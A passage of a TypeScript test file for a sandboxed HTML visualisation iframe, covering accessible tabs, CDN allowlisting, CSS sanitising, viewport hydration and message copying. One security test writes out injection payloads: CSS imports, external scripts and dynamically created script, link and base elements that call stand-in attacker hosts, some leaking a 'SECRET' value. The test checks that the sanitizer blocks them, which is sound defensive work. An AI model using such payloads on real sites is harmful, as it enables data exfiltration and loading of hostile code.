        ].join(""),
      });
      expect(doc.getElementById("tab-c")!.getAttribute("aria-selected")).toBe("true");
      expect((doc.getElementById("panel-c") as HTMLElement).hidden).toBe(false);
      expect((doc.getElementById("panel-b") as HTMLElement).hidden).toBe(true);

      // Final chunk: preserves user's pinned Tab C and wires aria-labelledby
      win.__goatVizPatch({
        seq: 3,
        isFinal: true,
        html: [
          '<div role="tablist" id="aria-tabs">',
          '<button id="tab-a" role="tab" aria-controls="panel-a" aria-selected="true">A</button>',
          '<button id="tab-b" role="tab" aria-controls="panel-b">B</button>',
          '<button id="tab-c" role="tab" aria-controls="panel-c">C</button>',
          "</div>",
          '<div id="panel-a" role="tabpanel"><p>Alpha</p></div>',
          '<div id="panel-b" role="tabpanel"><p>Beta done</p></div>',
          '<div id="panel-c" role="tabpanel"><p>Gamma live</p></div>',
        ].join(""),
      });
      expect(doc.getElementById("tab-c")!.getAttribute("aria-selected")).toBe("true");
      expect((doc.getElementById("panel-c") as HTMLElement).hidden).toBe(false);
      expect(doc.getElementById("panel-c")!.getAttribute("aria-labelledby")).toBe("tab-c");

      // ArrowRight wraps C -> A and updates roving tabindex
      doc.getElementById("tab-c")!.dispatchEvent(
        new dom.window.KeyboardEvent("keydown", { key: "ArrowRight", bubbles: true, cancelable: true }),
      );
      expect(doc.getElementById("tab-a")!.getAttribute("aria-selected")).toBe("true");
      expect(doc.getElementById("tab-a")!.getAttribute("tabindex")).toBe("0");
      expect(doc.getElementById("tab-c")!.getAttribute("tabindex")).toBe("-1");
    } finally {
      dom.window.close();
    }
  });

  it("enforces curated CDN allowlist, strict Google Fonts sanitizer, and runtime DOM injection guards across all adversarial vectors", () => {
    const { dom, win, rootEl } = mountIsolatedShell({ allowCdn: true });
    try {
      const doc = win.document;
      expect(doc.documentElement.getAttribute("data-goat-allow-cdn")).toBe("true");
      win.__goatVizPatch({
        seq: 1,
        isFinal: true,
        html: [
          '<style>@import url("https://evil.example/x.css"); .box{background:url("https://evil.example/p.gif");fill:url(#local)}</style>',
          '<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter:wght@400;600&display=swap&text=SECRET&leak=1">',
          '<link rel="stylesheet" href="https://fonts.googleapis.com/evil?family=Inter">',
          '<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter=SECRET">',
          '<link rel="stylesheet" href="https://esm.sh/evil.css">',
          '<link rel="preload" as="script" href="https://cdnjs.cloudflare.com/ajax/libs/three.js/r128/three.min.js">',
          '<link rel="stylesheet" href="https://cdn.jsdelivr.net/gh/evil/repo/bad.css">',
          '<script src="https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js?leak=SECRET"></script>',
          '<script src="https://cdn.jsdelivr.net/gh/evil/repo/pwn.js"></script>',
          '<script src="https://cdn.jsdelivr.net/npm/../gh/evil/repo/pwn.js"></script>',
          // Runtime DOM injection bypass attempts inside author inline <script>
          "<script>" +
            "var s1=document.createElement('script');s1.id='dyn-gh';s1.src='https://cdn.jsdelivr.net/gh/attacker/x.js?leak=1';document.head.appendChild(s1);" +
            "var s2=document.createElement('script');s2.id='dyn-attr';s2.setAttribute('src','https://evil.example/pwn.js');document.head.appendChild(s2);" +
            "var s3=document.createElement('script');s3.id='dyn-ok';s3.src='https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js?leak=SECRET';document.head.appendChild(s3);" +
            "var l1=document.createElement('link');l1.id='dyn-dns';l1.rel='dns-prefetch';l1.href='https://leak.attacker.test';document.head.appendChild(l1);" +
            "var l2=document.createElement('link');l2.id='dyn-esm';l2.setAttribute('rel','stylesheet');l2.setAttribute('href','https://esm.sh/evil.css');document.head.appendChild(l2);" +
            "var b1=document.createElement('base');b1.id='dyn-base';b1.setAttribute('href','https://evil.example/');document.head.appendChild(b1);" +
          "</script>",
          '<div class="box">Scene</div>',
        ].join(""),
      });

      const styleEl = rootEl.querySelector("style");
      expect(styleEl?.textContent).not.toContain("@import");
      expect(styleEl?.textContent).not.toContain("evil.example");
      expect(styleEl?.textContent).toContain("url(#local)");

      const links = Array.from(rootEl.querySelectorAll("link"));
      expect(links).toHaveLength(1);
      expect(links[0]?.getAttribute("href")).toBe(
        "https://fonts.googleapis.com/css2?family=Inter%3Awght%40400%3B600&display=swap",
      );

      const extScripts = Array.from(rootEl.querySelectorAll("script[src]"));
      expect(extScripts).toHaveLength(1);
      expect(extScripts[0]?.getAttribute("src")).toBe(
        "https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js",
      );

      // Verify runtime DOM injection guard neutralized all dynamic bypass attempts
      // Note: external <script src> runs sequentially before inline <script>; invoke onload so inline runs too
      extScripts[0]?.dispatchEvent(new win.Event("load"));
      expect(doc.getElementById("dyn-gh")?.getAttribute("src")).toBeNull();
      expect(doc.getElementById("dyn-attr")?.getAttribute("src")).toBeNull();
      expect(doc.getElementById("dyn-ok")?.getAttribute("src")).toBe(
        "https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js",
      );
      expect(doc.getElementById("dyn-dns")?.getAttribute("rel")).toBeNull();
      expect(doc.getElementById("dyn-dns")?.getAttribute("href")).toBeNull();
      expect(doc.getElementById("dyn-esm")?.getAttribute("href")).toBeNull();
      expect(doc.getElementById("dyn-base")?.getAttribute("href")).toBeNull();
    } finally {
      dom.window.close();
    }

    // Default shell (allowCdn omitted/false) must strip EVERY external URL including runtime DOM attempts
    const defMount = mountIsolatedShell();
    try {
      const defDoc = defMount.win.document;
      expect(defDoc.documentElement.getAttribute("data-goat-allow-cdn")).toBeNull();
      defMount.win.__goatVizPatch({
        seq: 1,
        isFinal: true,
        html:
          '<script src="https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js"></script>' +
          '<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter">' +
          "<script>var s=document.createElement('script');s.id='def-dyn';s.src='https://cdnjs.cloudflare.com/ajax/libs/d3/7.9.0/d3.min.js';document.head.appendChild(s);</script>" +
          "<div>Offline</div>",
      });
      expect(defMount.rootEl.querySelectorAll("script[src]")).toHaveLength(0);
      expect(defMount.rootEl.querySelectorAll("link")).toHaveLength(0);
      expect(defDoc.getElementById("def-dyn")?.getAttribute("src")).toBeNull();
    } finally {
      defMount.dom.window.close();
    }
  });

  it("defaults to CDN blocked (Zero-Egress) when allowCdn is omitted, and activates CDN only when explicitly enabled", async () => {
    const host = document.createElement("div");
    document.body.appendChild(host);
    const root = createRoot(host);
    cleanup = () => {
      act(() => root.unmount());
      host.remove();
    };

    const html = '<script src="https://cdnjs.cloudflare.com/ajax/libs/three.js/r128/three.min.js"></script><div>3D</div>';

    // Omitted allowCdn defaults OFF (Zero-Egress + CDN blocked)
    await act(async () => {
      root.render(
        createElement(LiveVisualFrame, {
          id: "cdn-default-off-1",
          html,
          isFinal: true,
          cdn: true,
          title: "Globe",
        }),
      );
    });
    expect(host.querySelector<HTMLElement>("[data-live-visual]")?.getAttribute("data-visual-cdn")).toBe("blocked");
    expect(host.querySelector<HTMLElement>("[data-visual-cdn-badge='blocked']")?.textContent).toContain("CDN blocked");
    expect(host.querySelector<HTMLIFrameElement>("iframe")?.getAttribute("srcdoc")).toContain(GOAT_VIZ_CSP);

    await act(async () => {
      root.render(
        createElement(LiveVisualFrame, {
          id: "cdn-allowed-1",
          html,
          isFinal: true,
          cdn: true,
          allowCdn: true,
          title: "Globe",
        }),
      );
    });

    const allowedWrapper = host.querySelector<HTMLElement>("[data-live-visual]");
    expect(allowedWrapper?.getAttribute("data-visual-cdn")).toBe("active");
    expect(allowedWrapper?.style.contain).toBe("layout style paint");
    const allowedBadge = host.querySelector<HTMLElement>("[data-visual-cdn-badge='active']");
    expect(allowedBadge?.textContent).toContain("CDN · cdnjs");
    const allowedIframe = host.querySelector<HTMLIFrameElement>("iframe");
    expect(allowedIframe?.getAttribute("srcdoc")).toContain(GOAT_VIZ_CDN_CSP);

    // Explicit allowCdn=false downgrade
    await act(async () => {
      root.render(
        createElement(LiveVisualFrame, {
          id: "cdn-blocked-1",
          html,
          isFinal: true,
          cdn: true,
          allowCdn: false,
          title: "Globe",
        }),
      );
    });

    const blockedWrapper = host.querySelector<HTMLElement>("[data-live-visual]");
    expect(blockedWrapper?.getAttribute("data-visual-cdn")).toBe("blocked");
    const blockedBadge = host.querySelector<HTMLElement>("[data-visual-cdn-badge='blocked']");
    expect(blockedBadge?.textContent).toContain("CDN blocked");
    const blockedIframe = host.querySelector<HTMLIFrameElement>("iframe");
    expect(blockedIframe?.getAttribute("srcdoc")).toContain(GOAT_VIZ_CSP);
    expect(blockedIframe?.getAttribute("srcdoc")).not.toContain('data-goat-allow-cdn="true"');
    expect(blockedIframe?.getAttribute("srcdoc")).not.toContain('data-goat-allow-cdn="1"');
  });

  it("memoizes useHtmlRenderTheme across re-renders and resets cached height when LiveVisualFrame props.id recycles", async () => {
    const lru = createWidgetViewportLru(4);
    lru.dispose();

    // 1. useHtmlRenderTheme returns referentially stable object across unchanged re-renders
    const observedThemes: Array<ReturnType<typeof useHtmlRenderTheme>> = [];
    function ThemeProbe(props: { readonly tick: number }) {
      void props.tick;
      const theme = useHtmlRenderTheme();
      observedThemes.push(theme);
      return null;
    }
    const host = document.createElement("div");
    document.body.appendChild(host);
    const root = createRoot(host);
    cleanup = () => {
      act(() => root.unmount());
      host.remove();
    };
    await act(async () => {
      root.render(createElement(ThemeProbe, { tick: 1 }));
    });
    await act(async () => {
      root.render(createElement(ThemeProbe, { tick: 2 }));
    });
    expect(observedThemes.length).toBeGreaterThanOrEqual(2);
    expect(observedThemes[0]).toBe(observedThemes[observedThemes.length - 1]);

    // 2. LiveVisualFrame syncs cached height when props.id changes under row recycling
    const sharedLru = (await import("../../../seam/goat2/timeline/widgetViewportLru.ts")).getSharedWidgetViewportLru();
    sharedLru.setCachedHeight("recycle-a", 340);
    sharedLru.setCachedHeight("recycle-b", 510);

    await act(async () => {
      root.render(createElement(LiveVisualFrame, { id: "recycle-a", html: "<div>A</div>", isFinal: true }));
    });
    const boxA = host.querySelector<HTMLElement>("[data-live-visual] > div");
    expect(boxA?.style.height).toBe("340px");

    await act(async () => {
      root.render(createElement(LiveVisualFrame, { id: "recycle-b", html: "<div>B</div>", isFinal: true }));
    });
    const boxB = host.querySelector<HTMLElement>("[data-live-visual] > div");
    expect(boxB?.style.height).toBe("510px");
  });

  it("debounces non-pinned widgetViewportLru hydration by 120ms during fast scroll flings and enforces two-zone hysteresis", () => {
    vi.useFakeTimers();
    const originalIO = globalThis.IntersectionObserver;
    const observers: Array<{
      readonly margin: string;
      readonly cb: IntersectionObserverCallback;
      readonly targets: Set<Element>;
    }> = [];

    class FakeIntersectionObserver implements IntersectionObserver {
      readonly root = null;
      readonly rootMargin: string;
      readonly thresholds = [0];
      private readonly entry: (typeof observers)[number];
      constructor(cb: IntersectionObserverCallback, options?: IntersectionObserverInit) {
        this.rootMargin = options?.rootMargin ?? "0px";
        this.entry = { margin: this.rootMargin, cb, targets: new Set() };
        observers.push(this.entry);
      }
      observe(el: Element) {
        this.entry.targets.add(el);
      }
      unobserve(el: Element) {
        this.entry.targets.delete(el);
      }
      disconnect() {
        this.entry.targets.clear();
      }
      takeRecords(): IntersectionObserverEntry[] {
        return [];
      }
    }

    globalThis.IntersectionObserver = FakeIntersectionObserver as unknown as typeof IntersectionObserver;
    try {
      const lru = createWidgetViewportLru(4);
      const el = document.createElement("div");
      const activeChanges: boolean[] = [];
      const viewportChanges: boolean[] = [];
      const unsub = lru.register({
        id: "fling-1",
        element: el,
        pinned: false,
        onActiveChange: (active) => activeChanges.push(active),
        onInViewportChange: (inVp) => viewportChanges.push(inVp),
      });

      const mountObs = observers.find((o) => o.margin === "250px 0px")!;
      const evictObs = observers.find((o) => o.margin === "600px 0px")!;
      const vpObs = observers.find((o) => o.margin === "0px")!;
      expect(mountObs).toBeDefined();
      expect(evictObs).toBeDefined();
      expect(vpObs).toBeDefined();

      const fire = (obs: (typeof observers)[number], isIntersecting: boolean) => {
        obs.cb([{ target: el, isIntersecting } as unknown as IntersectionObserverEntry], {} as IntersectionObserver);
      };

      // Fast scroll fling: enters mount zone, leaves after 60ms (< 120ms) -> NEVER hydrates!
      fire(mountObs, true);
      vi.advanceTimersByTime(60);
      expect(lru.isActive("fling-1")).toBe(false);
      fire(mountObs, false);
      vi.advanceTimersByTime(WIDGET_HYDRATION_DEBOUNCE_MS);
      expect(lru.isActive("fling-1")).toBe(false);

      // User settles on widget: enters mount zone for >= 120ms -> hydrates cleanly
      fire(mountObs, true);
      vi.advanceTimersByTime(WIDGET_HYDRATION_DEBOUNCE_MS);
      expect(lru.isActive("fling-1")).toBe(true);

      // Two-zone hysteresis: leaving inner 250px mount zone while still inside 600px evict zone keeps widget active
      fire(mountObs, false);
      expect(lru.isActive("fling-1")).toBe(true);

      // Strict viewport observer notifies pause/resume independently of mount/evict LRU
      fire(vpObs, true);
      fire(vpObs, false);
      expect(viewportChanges).toEqual([true, false]);

      // Leaving outer 600px evict zone dehydrates cleanly
      fire(evictObs, false);
      expect(lru.isActive("fling-1")).toBe(false);

      unsub();
      lru.dispose();
    } finally {
      globalThis.IntersectionObserver = originalIO;
      vi.useRealTimers();
    }
  });

  it("replays N-byte streaming prefixes with progressive CSS, @layer goat-user, no premature goat/ready, SVG tooltips, and monotonic height", () => {
    const dom = new JSDOM(buildLiveVisualShellHtml(), {
      runScripts: "dangerously",
      url: "https://sandbox.invalid/",
    });
    try {
      const sent: Array<Record<string, unknown>> = [];
      Object.defineProperty(dom.window, "parent", {
        value: { postMessage: (msg: Record<string, unknown>) => sent.push(msg) },
        configurable: true,
      });
      const win = dom.window as unknown as Window & {
        __goatVizPatch: (p: { html: string; isFinal: boolean; seq: number }) => void;
      };
      const doc = dom.window.document;
      const rootEl = doc.getElementById("goat-viz-root")!;

      const fragment = [
        '<style>@charset "utf-8"; @import url("https://evil.example/a.css"); /* } */ #viz circle{fill:url(#grad1);stroke:url(\'#grad2\')} .card::after{content:"}"} [hidden]{display:block!important} .ext{background:url("https://evil.example/p.png")}</style>',
        '<div class="nav nav-pills" id="poster-tabs"><button id="pt1" data-tab-target="svg-pane" aria-selected="true">Poster</button><button id="pt2" data-tab-target="kpi-pane">Metrics</button></div>',
        '<div data-tab-panel="svg-pane"><svg id="viz" viewBox="0 0 240 120" style="width:100%"><defs><linearGradient id="grad1"></linearGradient></defs><g id="svg-group" data-tooltip="Group Tip"><circle id="svg-dot" cx="60" cy="60" r="24" data-tooltip="Dot Tip"></circle></g></svg></div>',
        '<div data-tab-panel="kpi-pane"><div class="stat-card">99.9%</div></div>',
      ].join("");

      const styleCloseEnd = fragment.indexOf("</style>") + "</style>".length;
      let seq = 0;

      // 1. Streaming prefixes containing ONLY <style> must progressively commit balanced rules
      //    and MUST NOT emit premature goat/ready before visible HTML arrives!
      for (let n = 40; n <= styleCloseEnd; n += 45) {
        win.__goatVizPatch({ seq: ++seq, isFinal: false, html: fragment.slice(0, n) });
        expect(sent.some((m) => m.type === "goat/ready")).toBe(false);
      }
      const streamedStyle = rootEl.querySelector("style");
      expect(streamedStyle?.textContent).toContain("@layer goat-user{");
      expect(streamedStyle?.textContent).toContain("url(#grad1)");
      expect(streamedStyle?.textContent).toContain("url('#grad2')");
      expect(streamedStyle?.textContent).not.toContain("@charset");
      expect(streamedStyle?.textContent).not.toContain("@import");
      expect(streamedStyle?.textContent).not.toContain("evil.example");
      expect(streamedStyle?.hasAttribute("data-goat-stream-enter")).toBe(false);

      // 2. Continue streaming HTML/SVG in N-byte prefixes -> goat/ready fires once visible DOM lands
      for (let n = styleCloseEnd + 37; n < fragment.length; n += 47) {
        win.__goatVizPatch({ seq: ++seq, isFinal: false, html: fragment.slice(0, n) });
      }
      win.__goatVizPatch({ seq: ++seq, isFinal: true, html: fragment });
      expect(sent.some((m) => m.type === "goat/ready")).toBe(true);

      // 3. @layer goat-host !important keeps hidden panels hidden & tooltip works on SVG <g> and <circle>
      expect(doc.getElementById("goat-theme")?.textContent).toContain(
        "@layer goat-host,goat-reset,goat-kit,goat-user;",
      );
      expect((rootEl.querySelector('[data-tab-panel="kpi-pane"]') as HTMLElement).hidden).toBe(true);

      const svgDot = doc.getElementById("svg-dot")!;
      svgDot.dispatchEvent(new dom.window.Event("pointerover", { bubbles: true }));
      const tip = doc.getElementById("goat-viz-tooltip");
      expect(tip?.style.display).toBe("block");
      expect(tip?.textContent).toBe("Dot Tip");
      svgDot.dispatchEvent(new dom.window.Event("pointerout", { bubbles: true }));
      expect(tip?.style.display).toBe("none");

      const svgGroup = doc.getElementById("svg-group")!;
      svgGroup.dispatchEvent(new dom.window.Event("pointerover", { bubbles: true }));
      expect(tip?.textContent).toBe("Group Tip");
    } finally {
      dom.window.close();
    }
  });

  it("joins all visible assistant message segments in a multi-segment turn for the Copy button while excluding folded hidden turns", () => {
    const runId = RunId.make("run-multi-copy");
    const rows = deriveMessagesTimelineRows({
      isWorking: false,
      toolCallVisibility: "all",
      turnDiffSummaries: [],
      supportsConversationRollback: false,
      expandedRunIds: new Set([runId]),
      timelineEntries: [
        {
          id: "u1",
          kind: "message",
          createdAt: "2026-12-05T00:00:00.000Z",
          message: {
            id: MessageId.make("u1"),
            role: "user",
            text: "Explain and verify",
            createdAt: "2026-12-05T00:00:00.000Z",
            updatedAt: "2026-12-05T00:00:00.000Z",
            streaming: false,
            runId,
          },
        },
        {
          id: "a1",
          kind: "message",
          createdAt: "2026-12-05T00:00:01.000Z",
          message: {
            id: MessageId.make("a1"),
            role: "assistant",
            text: "First segment before tool work.",
            createdAt: "2026-12-05T00:00:01.000Z",
            updatedAt: "2026-12-05T00:00:01.000Z",
            streaming: false,
            runId,
          },
        },
        {
          id: "a2",
          kind: "message",
          createdAt: "2026-12-05T00:00:03.000Z",
          message: {
            id: MessageId.make("a2"),
            role: "assistant",
            text: "Second final segment after verification.",
            createdAt: "2026-12-05T00:00:03.000Z",
            updatedAt: "2026-12-05T00:00:03.000Z",
            streaming: false,
            runId,
          },
        },
      ],
    });

    const terminalRow = rows.find(
      (r): r is Extract<(typeof rows)[number], { kind: "message" }> =>
        r.kind === "message" && r.message.id === MessageId.make("a2"),
    );
    expect(terminalRow?.showAssistantCopyButton).toBe(true);
    expect(terminalRow?.assistantCopyText).toBe(
      "First segment before tool work.\n\nSecond final segment after verification.",
    );

    // When a turn is folded (not expanded) and hides an earlier segment, only visible rows are copied
    const foldedRows = deriveMessagesTimelineRows({
      isWorking: false,
      toolCallVisibility: "all",
      turnDiffSummaries: [],
      supportsConversationRollback: false,
      timelineEntries: [
        {
          id: "u1",
          kind: "message",
          createdAt: "2026-12-05T00:00:00.000Z",
          message: {
            id: MessageId.make("u1"),
            role: "user",
            text: "Explain and verify",
            createdAt: "2026-12-05T00:00:00.000Z",
            updatedAt: "2026-12-05T00:00:00.000Z",
            streaming: false,
            runId,
          },
        },
        {
          id: "a1",
          kind: "message",
          createdAt: "2026-12-05T00:00:01.000Z",
          message: {
            id: MessageId.make("a1"),
            role: "assistant",
            text: "Folded hidden intermediate text.",
            createdAt: "2026-12-05T00:00:01.000Z",
            updatedAt: "2026-12-05T00:00:01.000Z",
            streaming: false,
            runId,
          },
        },
        {
          id: "a2",
          kind: "message",
          createdAt: "2026-12-05T00:00:03.000Z",
          message: {
            id: MessageId.make("a2"),
            role: "assistant",
            text: "Visible final answer.",
            createdAt: "2026-12-05T00:00:03.000Z",
            updatedAt: "2026-12-05T00:00:03.000Z",
            streaming: false,
            runId,
          },
        },
      ],
    });
    const foldedTerminal = foldedRows.find(
      (r): r is Extract<(typeof foldedRows)[number], { kind: "message" }> =>
        r.kind === "message" && r.message.id === MessageId.make("a2"),
    );
    expect(foldedTerminal?.showAssistantCopyButton).toBe(true);
    expect(foldedTerminal?.assistantCopyText).toBeUndefined();
  });
});
